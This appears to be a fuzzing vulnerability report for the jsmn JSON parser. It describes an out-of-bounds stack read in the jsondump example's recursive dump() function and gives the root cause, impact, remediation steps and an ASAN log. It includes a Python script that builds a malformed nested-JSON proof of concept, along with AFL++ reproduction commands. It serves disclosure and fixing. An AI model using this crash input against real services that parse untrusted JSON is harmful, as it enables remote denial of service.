# jsmn

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125
**Upstream report**: [#249](https://github.com/zserge/jsmn/issues/249)
**Evidence type**: ASAN

---


## Finding 1: jsondump.c dump() recursively walks the token tree and reads past the toks[1024] stack array (stack-buffer-overflow)

- **Severity**: medium
- **CWE**: CWE-121
- **Sanitizer**: AddressSanitizer
- **Location**: `harness.c:39 (inlined from example/jsondump.c:35) printf("%.*s", t->end - t->start, js + t->start); recursive OOB point harness.c:52/55 (jsondump.c:48/51) j += dump(js, key / t + 1 + j, count - j, indent + 1); caller harness.c:93 jsmntok_t toks[1024]`

**Root cause.** dump() in example/jsondump.c recursively walks the token tree produced by jsmn_parse and blindly trusts each container token's size field (the number of children of an object/array). Under jsmn's default non-strict mode, malformed JSON can make a container's size disagree with the actual number of child tokens. This POC is a 510-level nested object chain {"a":   ...} (the 3rd and 401st levels have their colon mutated to '(' and 'd', tail is { + 511 closing braces), which makes jsmn_parse succeed with 1023 tokens while exactly exhausting the 1024-element stack array toks[1024] (each jsmntok_t is 16 bytes, the array is 16384 bytes, stack object [64,16448)). dump's object branch loops over t->size, advancing key = t + 1 + j; at depth it walks past the end of toks[1024] and reads the out-of-bounds token's end/start/type/size fields (READ of size 4) inside printf("%.*s", t->end - t->start, js + t->start), hitting the stack right redzone (f3); ASAN reports stack-buffer-overflow.

**Impact.** Deterministically triggerable process crash (denial of service). Any program that feeds untrusted JSON to jsmn_parse and then walks the token tree on success (HTTP API body parsing, WebSocket/long-lived message handling, config files, CLI stdin, etc.) can be crashed remotely or locally with a ~4.6KB malformed JSON blob, with no special privileges. Secondary effect: in non-ASAN builds the out-of-bounds 4 bytes are read from stack memory right after toks[1024], and t->end - t->start becomes the printf precision, potentially printing adjacent stack bytes to stdout — a conditional stack info-leak. The bug is a read-only OOB with no write primitive, so code execution (RCE) is not achievable.

**Remediation.** 1) Add a token-array upper bound to dump() (e.g. a const jsmntok_t *tokens_end or a max token index) and check t < tokens_end before every recursive call / dereference, returning early on overflow; 2) in the OBJECT/ARRAY branches validate j + 1 <= count (count == p.toknext) after accumulating j so that t + 1 + j never passes the token count returned by parse; 3) iterate only over the number of tokens jsmn_parse returned instead of trusting container size; 4) more fundamentally, make the returned token tree's size field self-consistent under non-strict mode, or document that size is unreliable in non-strict mode; 5) cap recursion depth to avoid stack exhaustion / runaway recursion on deep nesting.

**Reproduction.**

- PoC file: `afl_crashes/id:000000,sig:06,src:000053,time:9107,execs:124272,op:quick,pos:20,val:+3`
- Exit code: `134`

```
=================================================================
==10==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x7b80c11c4040 at pc 0x55c30e431c57 bp 0x7ffce4ded8f0 sp 0x7ffce4ded8e8
READ of size 4 at 0x7b80c11c4040 thread T0
    #0 0x55c30e431c56  (/out/jsmn_fuzzer+0x118c56)
    #1 0x55c30e43141f  (/out/jsmn_fuzzer+0x11841f)
    #2 0x55c30e43141f  (/out/jsmn_fuzzer+0x11841f)
    ...  (addr2line symbolized: #0 = dump() harness.c:39 printf("%.*s",...), #1..#116 = dump() recursive call sites harness.c:52/55, 116 recursive frames in total)
Address 0x7b80c11c4040 is located in stack of thread T0 at offset 16448 in frame
    #0 0x55c30e430e27  (/out/jsmn_fuzzer+0x117e27)
  This frame has 2 object(s):
    [32, 44) 'p' (line 92)
    [64, 16448) 'toks' (line 93) <== Memory access at offset 16448 overflows this variable
HINT: this may be a false positive if your program uses some custom stack unwind mechanism, swapcontext or vfork
      (longjmp and C++ exceptions *are* supported)
SUMMARY: AddressSanitizer: stack-buffer-overflow (/out/jsmn_fuzzer+0x118c56)
Shadow bytes around the buggy address:
  ...
=>0x7b80c11c4000: 00 00 00 00 00 00 00 00[f3]f3 f3 f3 f3 f3 f3 f3
  0x7b80c11c4080: f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3
  0x7b80c11c4100: f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3
  ...
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  ...
==10==ABORTING
```

**Reproducer command.**

```bash
# ==== standalone reproduction (any machine with the AFL++ toolchain) ====
# prerequisite: afl-clang-fast + libAFLDriver.a (AFL++ 4.34a), jsmn.h, harness.c (see this report reproduction_kit)
#
# 1) generate the POC byte by byte (sha256=01ef5c057d182c93d7e645bb4a065408eec095150dfc680e8f99a4b2e14ea354)
python3 - <<'EOF'
seps = [':'] * 510
seps[2] = '('      # level 3: colon -> '(' (AFL mutation point)
seps[400] = 'd'    # level 401: colon -> 'd' (AFL mutation point)
poc = b''.join(b'{"a"' + s.encode() + b'   ' for s in seps) + b'{' + b'}' * 511
open('crash.bin', 'wb').write(poc)
print('written', len(poc), 'bytes')
EOF
#
# 2) get the jsmn single-header library and place harness.c
#    git clone https://github.com/zserge/jsmn.git && cd jsmn
#    # save reproduction_kit.harness_c as harness.c (the full source is embedded in this report)
#
# 3) build (instrumentation consistent with AEGIS build_report.json)
export AFL_PATH=/path/to/aflplusplus
export CC=$AFL_PATH/afl-clang-fast
export AFL_USE_ASAN=1 AFL_USE_UBSAN=1
$CC -fsanitize=address,undefined -fno-sanitize-recover=all -I. harness.c $AFL_PATH/libAFLDriver.a -o jsmn_fuzzer
#
# 4) reproduce: use crash.bin as the only seed, AFL persistent+shmem mode (stack-layout-sensitive crashes require a persistent loop)
mkdir -p seed_dir && cp crash.bin seed_dir/
export ASAN_OPTIONS=abort_on_error=1:detect_leaks=0:symbolize=1:log_path=./asan_
afl-fuzz -i seed_dir -o afl_out -m none -V 12 -- ./jsmn_fuzzer @@
# expected: saved_crashes>=1 within 12 seconds (sig:06 SIGABRT), a crash file appears in afl_out/default/crashes/,
# and produce asan_*.log report: ERROR: AddressSanitizer: stack-buffer-overflow ... READ of size 4.
# note: a single ./jsmn_fuzzer crash.bin may exit=0 (no sanitizer output), this is a normal stack-layout-sensitive phenomenon,
# does not mean the defect does not exist; it must be reproduced under a persistent loop (afl-fuzz).
```

---
